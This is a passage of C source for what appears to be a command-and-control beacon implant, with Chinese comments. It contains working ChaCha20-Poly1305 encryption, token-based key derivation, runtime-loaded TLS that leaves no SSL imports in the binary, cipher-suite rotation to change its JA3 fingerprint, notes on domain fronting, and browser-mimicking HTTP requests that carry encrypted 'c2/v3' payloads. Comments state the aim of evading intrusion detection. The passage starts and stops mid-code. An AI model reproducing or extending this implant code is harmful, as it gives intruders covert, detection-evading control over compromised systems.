        ssize_t got = read(fd, b, n);
        close(fd);
        if (got == (ssize_t)n) return;
    }
    for (size_t i = 0; i < n; i++) b[i] = (uint8_t)(rand() & 0xFF);
}

/* AEAD encrypt */
static int _aead_enc(const uint8_t *key,const uint8_t *nonce,
                      const uint8_t *aad,size_t aad_len,
                      const uint8_t *pt,size_t pt_len,
                      uint8_t *ct,uint8_t *tag){
    cc_ctx cc;uint8_t pk[64]={0};
    _cc_init(&cc,key,nonce,0);_cc_xor(&cc,pk,pk,64);
    _cc_init(&cc,key,nonce,1);_cc_xor(&cc,ct,pt,pt_len);
    size_t aad_pad=(16-(aad_len&15))&15;
    size_t ct_pad=(16-(pt_len&15))&15;
    size_t mml=aad_len+aad_pad+pt_len+ct_pad+16;
    uint8_t *mm=(uint8_t*)malloc(mml);if(!mm)return-1;
    size_t o=0;memcpy(mm+o,aad,aad_len);o+=aad_len;
    memset(mm+o,0,aad_pad);o+=aad_pad;
    memcpy(mm+o,ct,pt_len);o+=pt_len;
    memset(mm+o,0,ct_pad);o+=ct_pad;
    _w32le(mm+o,(uint32_t)aad_len);_w32le(mm+o+4,0);o+=8;
    _w32le(mm+o,(uint32_t)pt_len);_w32le(mm+o+4,0);o+=8;
    _poly_mac(pk,mm,mml,tag);free(mm);return 0;
}

/* AEAD decrypt, -1 if tag mismatch */
static int _aead_dec(const uint8_t *key,const uint8_t *nonce,
                      const uint8_t *aad,size_t aad_len,
                      const uint8_t *ct,size_t ct_len,
                      const uint8_t *tag,uint8_t *pt){
    cc_ctx cc;uint8_t pk[64]={0},ctag[16];
    _cc_init(&cc,key,nonce,0);_cc_xor(&cc,pk,pk,64);
    size_t aad_pad=(16-(aad_len&15))&15;
    size_t ct_pad=(16-(ct_len&15))&15;
    size_t mml=aad_len+aad_pad+ct_len+ct_pad+16;
    uint8_t *mm=(uint8_t*)malloc(mml);if(!mm)return-1;
    size_t o=0;memcpy(mm+o,aad,aad_len);o+=aad_len;
    memset(mm+o,0,aad_pad);o+=aad_pad;
    memcpy(mm+o,ct,ct_len);o+=ct_len;
    memset(mm+o,0,ct_pad);o+=ct_pad;
    _w32le(mm+o,(uint32_t)aad_len);_w32le(mm+o+4,0);o+=8;
    _w32le(mm+o,(uint32_t)ct_len);_w32le(mm+o+4,0);o+=8;
    _poly_mac(pk,mm,mml,ctag);free(mm);
    uint8_t d=0;for(int i=0;i<16;i++)d|=tag[i]^ctag[i];
    if(d)return-1;
    _cc_init(&cc,key,nonce,1);_cc_xor(&cc,pt,ct,ct_len);return 0;
}

/* ═══════════════════════════════════════════════════════
 * §3 SHA256 + HMAC-SHA256 + HKDF
 * ═══════════════════════════════════════════════════════ */
#define SH256_BL 64
#define SH256_DL 32
typedef struct{uint32_t s[8];uint64_t c;uint8_t b[64];size_t bl;}sh256_ctx;

static uint32_t _rr32(uint32_t v,int n){return(v>>n)|(v<<(32-n));}
static const uint32_t _sk[64]={
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,
    0xab1c5ed5,0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,
    0x9bdc06a7,0xc19bf174,0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,
    0x4a7484aa,0x5cb0a9dc,0x76f988da,0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,
    0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,0x27b70a85,0x2e1b2138,0x4d2c6dfc,
    0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,0xa2bfe8a1,0xa81a664b,
    0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,0x19a4c116,
    0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2};
static void _sh_init(sh256_ctx*c){
    c->s[0]=0x6a09e667;c->s[1]=0xbb67ae85;c->s[2]=0x3c6ef372;c->s[3]=0xa54ff53a;
    c->s[4]=0x510e527f;c->s[5]=0x9b05688c;c->s[6]=0x1f83d9ab;c->s[7]=0x5be0cd19;
    c->c=0;c->bl=0;
}
static void _sh_xf(sh256_ctx*c,const uint8_t*d){
    uint32_t w[64],x[8];
    for(int i=0;i<16;i++)w[i]=((uint32_t)d[i*4]<<24)|((uint32_t)d[i*4+1]<<16)|((uint32_t)d[i*4+2]<<8)|(uint32_t)d[i*4+3];
    for(int i=16;i<64;i++){uint32_t s0=_rr32(w[i-15],7)^_rr32(w[i-15],18)^(w[i-15]>>3),s1=_rr32(w[i-2],17)^_rr32(w[i-2],19)^(w[i-2]>>10);w[i]=w[i-16]+s0+w[i-7]+s1;}
    for(int i=0;i<8;i++)x[i]=c->s[i];
    for(int i=0;i<64;i++){uint32_t S1=_rr32(x[4],6)^_rr32(x[4],11)^_rr32(x[4],25),ch=(x[4]&x[5])^((~x[4])&x[6]),t1=x[7]+S1+ch+_sk[i]+w[i],S0=_rr32(x[0],2)^_rr32(x[0],13)^_rr32(x[0],22),maj=(x[0]&x[1])^(x[0]&x[2])^(x[1]&x[2]),t2=S0+maj;
    x[7]=x[6];x[6]=x[5];x[5]=x[4];x[4]=x[3]+t1;x[3]=x[2];x[2]=x[1];x[1]=x[0];x[0]=t1+t2;}
    for(int i=0;i<8;i++)c->s[i]+=x[i];
}
static void _sh_up(sh256_ctx*c,const uint8_t*d,size_t n){
    c->c+=n;size_t o=0;
    if(c->bl){size_t f=SH256_BL-c->bl;if(n<f){memcpy(c->b+c->bl,d,n);c->bl+=n;return;}
    memcpy(c->b+c->bl,d,f);_sh_xf(c,c->b);o=f;c->bl=0;}
    while(o+SH256_BL<=n){_sh_xf(c,d+o);o+=SH256_BL;}
    if(o<n){memcpy(c->b,d+o,n-o);c->bl=n-o;}
}
static void _sh_fi(sh256_ctx*c,uint8_t*dg){
    uint64_t bits=c->c*8;
    c->b[c->bl++]=0x80;
    if(c->bl>56){memset(c->b+c->bl,0,64-c->bl);_sh_xf(c,c->b);c->bl=0;}
    memset(c->b+c->bl,0,56-c->bl);
    c->b[56]=(uint8_t)(bits>>56);c->b[57]=(uint8_t)(bits>>48);
    c->b[58]=(uint8_t)(bits>>40);c->b[59]=(uint8_t)(bits>>32);
    c->b[60]=(uint8_t)(bits>>24);c->b[61]=(uint8_t)(bits>>16);
    c->b[62]=(uint8_t)(bits>>8);c->b[63]=(uint8_t)(bits);
    _sh_xf(c,c->b);
    for(int i=0;i<8;i++){dg[i*4]=(uint8_t)(c->s[i]>>24);dg[i*4+1]=(uint8_t)(c->s[i]>>16);dg[i*4+2]=(uint8_t)(c->s[i]>>8);dg[i*4+3]=(uint8_t)(c->s[i]);}
}

static void _hmac(const uint8_t *key,size_t kl,const uint8_t *msg,size_t ml,uint8_t *dg){
    uint8_t kp[SH256_BL]={0},ok[SH256_BL],ik[SH256_BL];sh256_ctx c;
    if(kl>SH256_BL){_sh_init(&c);_sh_up(&c,key,kl);_sh_fi(&c,kp);}
    else memcpy(kp,key,kl);
    for(int i=0;i<SH256_BL;i++){ok[i]=kp[i]^0x5c;ik[i]=kp[i]^0x36;}
    _sh_init(&c);_sh_up(&c,ik,SH256_BL);_sh_up(&c,msg,ml);_sh_fi(&c,dg);
    _sh_init(&c);_sh_up(&c,ok,SH256_BL);_sh_up(&c,dg,SH256_DL);_sh_fi(&c,dg);
}

static void _derive_key(const char *token,const uint8_t *salt,size_t sl,uint8_t *ok){
    uint8_t prk[SH256_DL];
    _hmac((const uint8_t*)salt,sl,(const uint8_t*)token,strlen(token),prk);
    uint8_t info=0x01;
    _hmac(prk,SH256_DL,&info,1,ok);
    for(int i=0;i<SH256_DL;i++)ok[i]^=prk[i];
}

/* ═══════════════════════════════════════════════════════
 * §4 动态 TLS 加载 — 真 TLS 1.3 握手
 *
 * 不使用假 ClientHello（v2.0 的错误）。
 * 运行时 dlopen libssl → dlsym 所有函数 → 完成真实 TLS 握手。
 *
 * 这解决了 v2.0 最致命的问题:
 *   - 假 ClientHello 不完成握手 → 协议异常
 *   - 明文/假 TLS → IDS 一眼识别
 *
 * 当前实现:
 *   - 动态加载, 不在编译时链接 libssl
 *   - 二进制中没有 SSL_* 符号导入
 *   - 如果 libssl 不可用 → 回退到 HTTP 明文 + 额外混淆
 * ═══════════════════════════════════════════════════════ */

/* OpenSSL 函数指针表 (全部运行时解析) */
typedef void*   (*fn_SSL_CTX_new)(const void*);
typedef void*   (*fn_SSL_new)(void*);
typedef int     (*fn_SSL_set_fd)(void*,int);
typedef int     (*fn_SSL_connect)(void*);
typedef int     (*fn_SSL_read)(void*,void*,int);
typedef int     (*fn_SSL_write)(void*,const void*,int);
typedef int     (*fn_SSL_pending)(void*);
typedef int     (*fn_SSL_shutdown)(void*);
typedef void    (*fn_SSL_free)(void*);
typedef void    (*fn_SSL_CTX_free)(void*);
typedef int     (*fn_SSL_CTX_set_cipher_list)(void*,const char*);
typedef const void* (*fn_TLS_client_method)(void);
typedef void*   (*fn_SSL_get_peer_certificate)(const void*);
typedef void    (*fn_X509_free)(void*);
typedef int     (*fn_X509_digest)(const void*,const void*,unsigned char*,unsigned int*);
typedef const void* (*fn_EVP_sha256)(void);

static struct {
    void *so_ssl;       /* dlopen handle */
    void *so_crypto;
    fn_TLS_client_method        TLS_client_method;
    fn_SSL_CTX_new              SSL_CTX_new;
    fn_SSL_new                  SSL_new;
    fn_SSL_set_fd               SSL_set_fd;
    fn_SSL_connect              SSL_connect;
    fn_SSL_read                 SSL_read;
    fn_SSL_write                SSL_write;
    fn_SSL_pending              SSL_pending;
    fn_SSL_shutdown             SSL_shutdown;
    fn_SSL_free                 SSL_free;
    fn_SSL_CTX_free             SSL_CTX_free;
    fn_SSL_CTX_set_cipher_list  SSL_CTX_set_cipher_list;
    /* 证书验证 (v3.0 cert pin) */
    fn_SSL_get_peer_certificate  SSL_get_peer_certificate;
    fn_X509_free                 X509_free;
    fn_X509_digest               X509_digest;
    fn_EVP_sha256                EVP_sha256;
    int available;
} _tls = {0};

/* ── 密码套件池: 每次连接随机排列以改变 JA3 指纹 ── */
static const char *_cipher_suites[] = {
    /* 现代安全套件 (TLS 1.3 优先) */
    "TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:"
    "ECDHE-RSA-AES256-GCM-SHA384:ECDHE-RSA-AES128-GCM-SHA256:"
    "ECDHE-RSA-CHACHA20-POLY1305:DHE-RSA-AES256-GCM-SHA384:"
    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES128-GCM-SHA256:"
    "ECDHE-ECDSA-CHACHA20-POLY1305",

    /* Firefox 133 典型套件 */
    "TLS_AES_256_GCM_SHA384:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_128_GCM_SHA256:"
    "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
    "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:"
    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384",

    /* Chrome 131 典型套件 */
    "TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256:TLS_AES_256_GCM_SHA384:"
    "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:"
    "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305",

    /* Safari 18 典型套件 */
    "TLS_AES_256_GCM_SHA384:TLS_AES_128_GCM_SHA256:TLS_CHACHA20_POLY1305_SHA256:"
    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-ECDSA-AES128-GCM-SHA256:"
    "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-AES256-GCM-SHA384:"
    "ECDHE-RSA-AES128-GCM-SHA256:ECDHE-RSA-CHACHA20-POLY1305:"
    "DHE-RSA-AES256-GCM-SHA384:DHE-RSA-AES128-GCM-SHA256"
};
#define CIPHER_COUNT (sizeof(_cipher_suites)/sizeof(_cipher_suites[0]))

static void _dbg(const char *fmt, ...); /* 前置声明, 定义在 main 之前 */

static int _tls_init(void) {
    if (_tls.available) return 0; /* 已初始化 */

    /* 尝试多个版本的 libssl */
    const char *ssl_paths[] = {
        "libssl.so.3",    /* OpenSSL 3.x */
        "libssl.so.1.1",  /* OpenSSL 1.1.x */
        "libssl.so",      /* 通用 */
        "libssl.so.30",   /* OpenSSL 3.0.x */
        NULL
    };
    const char *crypto_paths[] = {
        "libcrypto.so.3", "libcrypto.so.1.1", "libcrypto.so", "libcrypto.so.30", NULL
    };

    /* dlopen libcrypto first (dependency of libssl) */
    for (int i = 0; crypto_paths[i]; i++) {
        _tls.so_crypto = dlopen(crypto_paths[i], RTLD_NOW | RTLD_GLOBAL);
        if (_tls.so_crypto) break;
    }
    if (!_tls.so_crypto) { FILE *_lf=fopen("/tmp/beacon.log","a"); if(_lf){fprintf(_lf,"dlopen libcrypto fail err=%s\n",dlerror());fclose(_lf);} return -1; } /* 不可用 */

    for (int i = 0; ssl_paths[i]; i++) {
        _tls.so_ssl = dlopen(ssl_paths[i], RTLD_NOW);
        if (_tls.so_ssl) break;
    }
    if (!_tls.so_ssl) { FILE *_lf=fopen("/tmp/beacon.log","a"); if(_lf){fprintf(_lf,"dlopen libssl fail err=%s\n",dlerror());fclose(_lf);} dlclose(_tls.so_crypto); return -1; }

    /* 解析所有符号 */
    #define _LOAD(name) \
        _tls.name = (fn_##name)dlsym(_tls.so_ssl, #name); \
        if (!_tls.name) { FILE *_lf=fopen("/tmp/beacon.log","a"); if(_lf){fprintf(_lf,"dlsym fail: %s err=%s\n",#name,dlerror());fclose(_lf);} dlclose(_tls.so_ssl); dlclose(_tls.so_crypto); return -1; }

    _LOAD(TLS_client_method);
    _LOAD(SSL_CTX_new);
    _LOAD(SSL_new);
    _LOAD(SSL_set_fd);
    _LOAD(SSL_connect);
    _LOAD(SSL_read);
    _LOAD(SSL_write);
    _LOAD(SSL_shutdown);
    _LOAD(SSL_free);
    _LOAD(SSL_CTX_free);
    _LOAD(SSL_CTX_set_cipher_list);
    #undef _LOAD

    /* 可选符号: 证书验证 (旧版 libssl 可能没有) */
    _tls.SSL_get_peer_certificate = (fn_SSL_get_peer_certificate)
        dlsym(_tls.so_ssl, "SSL_get_peer_certificate");
    _tls.X509_free = (fn_X509_free)dlsym(_tls.so_crypto, "X509_free");
    _tls.X509_digest = (fn_X509_digest)dlsym(_tls.so_crypto, "X509_digest");
    _tls.EVP_sha256 = (fn_EVP_sha256)dlsym(_tls.so_crypto, "EVP_sha256");
    _tls.SSL_pending = (fn_SSL_pending)dlsym(_tls.so_ssl, "SSL_pending");

    _tls.available = 1;
    return 0;
}

/* ── 证书固定验证: 比对服务器证书 SHA256 指纹 ── */
static int _tls_verify_cert(void *ssl) {
    const char *pin = CERT_PIN;
    if (!pin[0]) return 0; /* 未配置 CERT_PIN → 跳过验证 */

    if (!_tls.SSL_get_peer_certificate || !_tls.X509_digest || !_tls.EVP_sha256)
        return 0; /* 符号不可用 → 跳过 (非致命) */

    void *cert = _tls.SSL_get_peer_certificate(ssl);
    if (!cert) return -1; /* 服务器未提供证书 */

    unsigned char fp[32]; unsigned int fplen = 0;
    const void *md = _tls.EVP_sha256();
    int ok = _tls.X509_digest(cert, md, fp, &fplen);
    _tls.X509_free(cert);
    if (!ok || fplen != 32) return -1;

    /* 常量时间比对 (防时序侧信道) */
    unsigned char diff = 0;
    for (int i = 0; i < 32; i++) {
        unsigned char expect;
        char hex[3] = {pin[i*2], pin[i*2+1], 0};
        expect = (unsigned char)strtol(hex, NULL, 16);
        diff |= fp[i] ^ expect;
    }
    return diff ? -1 : 0;
}

/*
 * 创建 TLS 连接:
 *   sockfd: 已建立的 TCP socket
 *   sni:    TLS SNI 主机名  (用于 Domain Fronting: SNI=可信域名, Host=你的域名)
 *   返回:   已 TLS 握手的 SSL* 指针 (void*), 或 NULL
 */
static void *_tls_connect(int sockfd, const char *sni) {
    if (_tls_init() < 0) return NULL;

    const void *method = _tls.TLS_client_method();
    void *ctx = _tls.SSL_CTX_new(method);
    if (!ctx) return NULL;

    /* 随机选择密码套件排列 → 改变 JA3 */
    int cidx = rand() % CIPHER_COUNT;
    _tls.SSL_CTX_set_cipher_list(ctx, _cipher_suites[cidx]);

    void *ssl = _tls.SSL_new(ctx);
    if (!ssl) { _tls.SSL_CTX_free(ctx); return NULL; }

    _tls.SSL_set_fd(ssl, sockfd);
    (void)sni; /* SNI 扩展已移除: SSL_set_tlsext_host_name 是宏非符号, dlsym 必然失败 */

    if (_tls.SSL_connect(ssl) != 1) {
        FILE *_lf=fopen("/tmp/beacon.log","a"); if(_lf){fprintf(_lf,"SSL_connect fail\n");fclose(_lf);}
        _tls.SSL_free(ssl);
        _tls.SSL_CTX_free(ctx);
        return NULL;
    }

    /* 证书固定验证 — 防止 MITM 解密 */
    if (_tls_verify_cert(ssl) < 0) {
        _tls.SSL_shutdown(ssl);
        _tls.SSL_free(ssl);
        _tls.SSL_CTX_free(ctx);
        return NULL;
    }

    /* ctx 不再需要 (OpenSSL 内部引用计数) */
    _tls.SSL_CTX_free(ctx);

    return ssl;
}

static void _tls_disconnect(void *ssl) {
    if (!ssl) return;
    _tls.SSL_shutdown(ssl);
    _tls.SSL_free(ssl);
}

static int _tls_read(void *ssl, uint8_t *buf, int len) {
    return _tls.SSL_read(ssl, buf, len);
}

static int _tls_write(void *ssl, const uint8_t *buf, int len) {
    return _tls.SSL_write(ssl, buf, len);
}

static int _tls_pending(void *ssl) {
    if (!ssl || !_tls.SSL_pending) return 0;
    return _tls.SSL_pending(ssl);
}

/* ═══════════════════════════════════════════════════════
 * §5 HTTP 协议伪装引擎
 *
 * 每条 HTTP 请求的组装逻辑:
 *   1. 随机选择 HTTP 方法 (GET/POST)
 *   2. 随机选择 Header 集合和排列顺序
 *   3. 随机路径参数
 *   4. 随机 UA
 *   5. 随机 Accept-*
 *   6. 如果 POST: body 是 Base64(加密数据)
 *   7. Sec-Fetch-* 头 (现代浏览器必备)
 * ═══════════════════════════════════════════════════════ */

/* base64 url-safe */
static char *_b64enc(const uint8_t *d, size_t n) {
    static const char t[]="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    size_t ol=((n+2)/3)*4;
    char *o=(char*)malloc(ol+1);if(!o)return NULL;
    size_t p=0;
    for(size_t i=0;i<n;i+=3){
        uint32_t v=(uint32_t)d[i]<<16;
        if(i+1<n)v|=(uint32_t)d[i+1]<<8;
        if(i+2<n)v|=(uint32_t)d[i+2];
        o[p++]=t[(v>>18)&0x3F];o[p++]=t[(v>>12)&0x3F];
        o[p++]=(i+1<n)?t[(v>>6)&0x3F]:'=';
        o[p++]=(i+2<n)?t[v&0x3F]:'=';
    }
    o[p]=0;return o;
}

/* base64 url-safe decode */
static uint8_t *_b64dec(const char *s, size_t *out_len) {
    static const int8_t dt[256]={
        ['A']=0,['B']=1,['C']=2,['D']=3,['E']=4,['F']=5,['G']=6,['H']=7,
        ['I']=8,['J']=9,['K']=10,['L']=11,['M']=12,['N']=13,['O']=14,['P']=15,
        ['Q']=16,['R']=17,['S']=18,['T']=19,['U']=20,['V']=21,['W']=22,['X']=23,
        ['Y']=24,['Z']=25,['a']=26,['b']=27,['c']=28,['d']=29,['e']=30,['f']=31,
        ['g']=32,['h']=33,['i']=34,['j']=35,['k']=36,['l']=37,['m']=38,['n']=39,
        ['o']=40,['p']=41,['q']=42,['r']=43,['s']=44,['t']=45,['u']=46,['v']=47,
        ['w']=48,['x']=49,['y']=50,['z']=51,['0']=52,['1']=53,['2']=54,['3']=55,
        ['4']=56,['5']=57,['6']=58,['7']=59,['8']=60,['9']=61,['-']=62,['_']=63,
    };
    size_t sl=strlen(s);while(sl>0&&(s[sl-1]=='\r'||s[sl-1]=='\n'))sl--;
    size_t mo=(sl/4)*3+3;
    uint8_t *o=(uint8_t*)malloc(mo);if(!o)return NULL;
    *out_len=0;
    for(size_t i=0;i+3<sl&&s[i]!='=';i+=4){
        uint32_t v=0;int valid=0;
        for(int j=0;j<4&&i+j<sl;j++){
            uint8_t c=(uint8_t)s[i+j];if(c=='=')break;
            int8_t val=(c<128)?dt[c]:-1;
            if(val>=0){v=(v<<6)|(uint32_t)val;valid++;}
        }
        if(valid>=4){if(*out_len+2<mo){o[(*out_len)++]=(uint8_t)((v>>16)&0xFF);o[(*out_len)++]=(uint8_t)((v>>8)&0xFF);o[(*out_len)++]=(uint8_t)(v&0xFF);}}
        else if(valid==3){if(*out_len+1<mo){o[(*out_len)++]=(uint8_t)((v>>10)&0xFF);o[(*out_len)++]=(uint8_t)((v>>2)&0xFF);}}
        else if(valid==2){if(*out_len<mo)o[(*out_len)++]=(uint8_t)((v>>4)&0xFF);}
    }
    return o;
}

/*
 * 构造 HTTP 请求 — 核心伪装函数
 *
 * 返回完整的 HTTP 请求文本 (malloc), 调用者负责 free()。
 *
 * 伪装要点:
 *   - Header 顺序随机排列 (不是固定顺序)
 *   - 部分请求用 GET (无 body), 部分用 POST
 *   - POST body 为加密+base64 数据
 *   - User-Agent 轮换
 *   - 每个请求的路径随机加 query params
 */
static char *_build_request(const char *method, const char *host,
                             const char *path, const char *ua,
                             const uint8_t *body, size_t body_len,
                             const uint8_t *key) {
    char *b64_body = NULL;
    size_t final_body_len = 0;

    if (body && body_len > 0) {
        /* AEAD 加密: nonce(12) + ct + tag(16), 再 base64 */
        uint8_t nonce[CC_NONCE];
        _rand_bytes(nonce, CC_NONCE);
        size_t enc_len = CC_NONCE + body_len + POLY_TAG;
        uint8_t *enc = (uint8_t*)malloc(enc_len);
        if (!enc) return NULL;
        memcpy(enc, nonce, CC_NONCE);
        if (_aead_enc(key, nonce, (const uint8_t*)"c2/v3", 5,
                      body, body_len, enc + CC_NONCE, enc + CC_NONCE + body_len) < 0) {
            free(enc); return NULL;
        }
        b64_body = _b64enc(enc, enc_len);
        free(enc);
        if (!b64_body) return NULL;
        final_body_len = strlen(b64_body) + 5; /* "data=" prefix */
    }

    /* 随机 query 参数（看起来像 analytics 追踪） */
    const char *query_params[] = {
        "?t=%lu&v=2",
        "?_=%lu",
        "?ts=%lu&seq=%d",
        "?r=%lu",
        "",                  /* no params */
    };
    int qp = rand() % 5;
    char query[128] = "";
    if (qp < 4) {
        snprintf(query, sizeof(query), query_params[qp],
                 (unsigned long)time(NULL), rand() % 10000);
    }

    /* 随机 Accept */
    const char *accepts[] = {
        "*/*",
        "application/json, text/plain, */*",
        "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    };

    /* 随机 Accept-Language */
    const char *langs[] = {
        "en-US,en;q=0.9",
        "zh-CN,zh;q=0.9,en;q=0.8",
        "en-US,en;q=0.9,de;q=0.8,fr;q=0.7",
    };

    /* 随机 Accept-Encoding */
    const char *encodings[] = {
        "gzip, deflate, br",
        "gzip, deflate, br, zstd",
    };

    /* 随机 Referer */
    char referer[384];
    snprintf(referer, sizeof(referer), "https://%s/", host);
    if (rand() % 3 == 0) { /* 有时加路径 */
        const char *ref_paths[] = {"/", "/app/", "/dashboard", "/docs"};
        snprintf(referer, sizeof(referer), "https://%s%s",
                 host, ref_paths[rand() % 4]);
    }

    /* 随机 X-Request-ID (看起来像 tracing) */
    char req_id[33];
    {
        uint8_t rid[16];
        for (int i = 0; i < 16; i++) rid[i] = (uint8_t)(rand() & 0xFF);
        for (int i = 0; i < 16; i++)
            sprintf(req_id + i*2, "%02x", rid[i]);
        req_id[32] = 0;
    }

    /* ── 组装 Header 列表 (随机顺序) ── */
    struct {
        const char *name;
        char value[512];
        int include;
    } headers[12];
    int hc = 0;

    /* 必需的 */
    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Host: %s", host);
    headers[hc++].include = 1;

    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "User-Agent: %s", ua);
    headers[hc++].include = 1;

    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Accept: %s", accepts[rand() % 3]);
    headers[hc++].include = 1;

    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Accept-Language: %s", langs[rand() % 3]);
    headers[hc++].include = 1;

    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Accept-Encoding: %s", encodings[rand() % 2]);
    headers[hc++].include = 1;

    if (body_len > 0) {
        snprintf(headers[hc].value, sizeof(headers[hc].value),
                 "Content-Type: application/x-www-form-urlencoded");
        headers[hc++].include = 1;

        snprintf(headers[hc].value, sizeof(headers[hc].value),
                 "Content-Length: %zu", final_body_len);
        headers[hc++].include = 1;
    }

    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Connection: keep-alive");
    headers[hc++].include = 1;

    /* Sec-Fetch 头 (现代浏览器必有) */
    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Sec-Fetch-Dest: empty");
    headers[hc++].include = 1;

    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Sec-Fetch-Mode: %s", body_len > 0 ? "cors" : "navigate");
    headers[hc++].include = 1;

    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Sec-Fetch-Site: same-origin");
    headers[hc++].include = 1;

    snprintf(headers[hc].value, sizeof(headers[hc].value),
             "Referer: %s", referer);
    headers[hc++].include = 1;

    /* ── Fisher-Yates 打乱 Header 顺序 ── */
    for (int i = hc - 1; i > 0; i--) {
        int j = rand() % (i + 1);
        /* swap headers[i] and headers[j] */
        char tmp[512];
        strcpy(tmp, headers[i].value);
        strcpy(headers[i].value, headers[j].value);
        strcpy(headers[j].value, tmp);
    }

    /* ── 生成请求文本 ── */
    size_t est = 4096 + (body_len > 0 ? final_body_len : 0) + (b64_body ? strlen(b64_body) : 0);
    char *req = (char*)malloc(est);
    if (!req) { free(b64_body); return NULL; }

    int off = snprintf(req, est, "%s %s%s HTTP/1.1\r\n", method, path, query);
    for (int i = 0; i < hc; i++) {
        off += snprintf(req + off, est - off, "%s\r\n", headers[i].value);
    }
    off += snprintf(req + off, est - off, "\r\n");
    if (body_len > 0 && b64_body) {
        off += snprintf(req + off, est - off, "data=%s", b64_body);
    }

    free(b64_body);
    return req;
}

/*
 * 发送 HTTP 请求并读取响应 (代码压缩: 合并发送+接收)
 * 返回响应 body (malloc), resp_len 为出参
 */
static uint8_t *_http_roundtrip(void *tls, sock_t fd,
                                  const char *method, const char *host,
                                  const char *path, const char *ua,
                                  const uint8_t *req_body, size_t req_body_len,
                                  const uint8_t *key,
                                  size_t *resp_len, int timeout_sec,
                                  int *sent_ok) {
    if (sent_ok) *sent_ok = 0;
    char *req = _build_request(method, host, path, ua, req_body, req_body_len, key);
    if (!req) { _dbg("build_request fail"); return NULL; }

    /* 发送 */
    int total = (int)strlen(req);
    _dbg("sending %d bytes: %.80s", total, req);
    int sent = 0;
    if (tls) {
        while (sent < total) {
            int n = _tls_write(tls, (const uint8_t*)(req + sent), total - sent);
            if (n <= 0) { _dbg("tls_write fail n=%d", n); free(req); return NULL; }
            sent += n;
        }
    } else {
        while (sent < total) {
            int n = sc_send(fd, req + sent, total - sent);
            if (n <= 0) { free(req); return NULL; }
            sent += n;
        }
    }
    _dbg("sent ok %d bytes", sent);
    if (sent_ok) *sent_ok = 1;
    free(req);

    /* 读取响应: 循环直到收到完整 HTTP 头 + Content-Length 指定的 body */
    size_t cap = 65536;
    char *rbuf = (char*)malloc(cap);
    if (!rbuf) return NULL;
    size_t rd_total = 0;
    int have_header = 0;
    long content_len = -1;
    time_t deadline = time(NULL) + (timeout_sec > 0 ? timeout_sec : 30);

    while (rd_total + 1 < cap) {
        if (time(NULL) >= deadline) { _dbg("read timeout"); free(rbuf); return NULL; }
        int r = 1;
        if (_tls_pending(tls) <= 0) {
            struct pollfd pfd;
            pfd.fd = fd;
            pfd.events = POLLIN;
            r = poll(&pfd, 1, 1000);
            if (r < 0) { free(rbuf); return NULL; }
            if (r == 0) continue;
        }

        int n;
        if (tls) {
            n = _tls_read(tls, (uint8_t*)rbuf + rd_total, (int)(cap - rd_total - 1));
        } else {
            n = sc_recv(fd, rbuf + rd_total, (int)(cap - rd_total - 1));
        }
        if (n <= 0) {
            /* EOF/连接关闭: 已有完整头则按已读数据处理, 否则失败 */
            if (n == 0 && have_header) break;
            _dbg("read fail n=%d", n);
            free(rbuf);
            return NULL;
        }
        rd_total += (size_t)n;
        rbuf[rd_total] = 0;

        if (!have_header) {
            char *lb = strstr(rbuf, "\r\n\r\n");
            if (lb) {
                have_header = 1;
                char *cl = strstr(rbuf, "Content-Length:");
                content_len = (cl && cl < lb) ? atol(cl + 15) : -1;
            }
        }
        if (have_header) {
            char *lb = strstr(rbuf, "\r\n\r\n");
            size_t header_len = (size_t)(lb + 4 - rbuf);
            if (content_len < 0) break; /* 无 Content-Length: 以已读数据为准 */
            if (rd_total >= header_len + (size_t)content_len) break;
        }
    }
    _dbg("read rd_total=%zu", rd_total);
    if (!have_header) { free(rbuf); return NULL; }

    /* 找 body */
    char *lb = strstr(rbuf, "\r\n\r\n");
    if (!lb) { free(rbuf); return NULL; }
    lb += 4;
    size_t blen = rd_total - (size_t)(lb - rbuf);

    /* 找 Content-Length 截断 */
    if (content_len > 0 && (size_t)content_len < blen) blen = (size_t)content_len;

    if (blen == 0) { free(rbuf); *resp_len = 0; return NULL; }

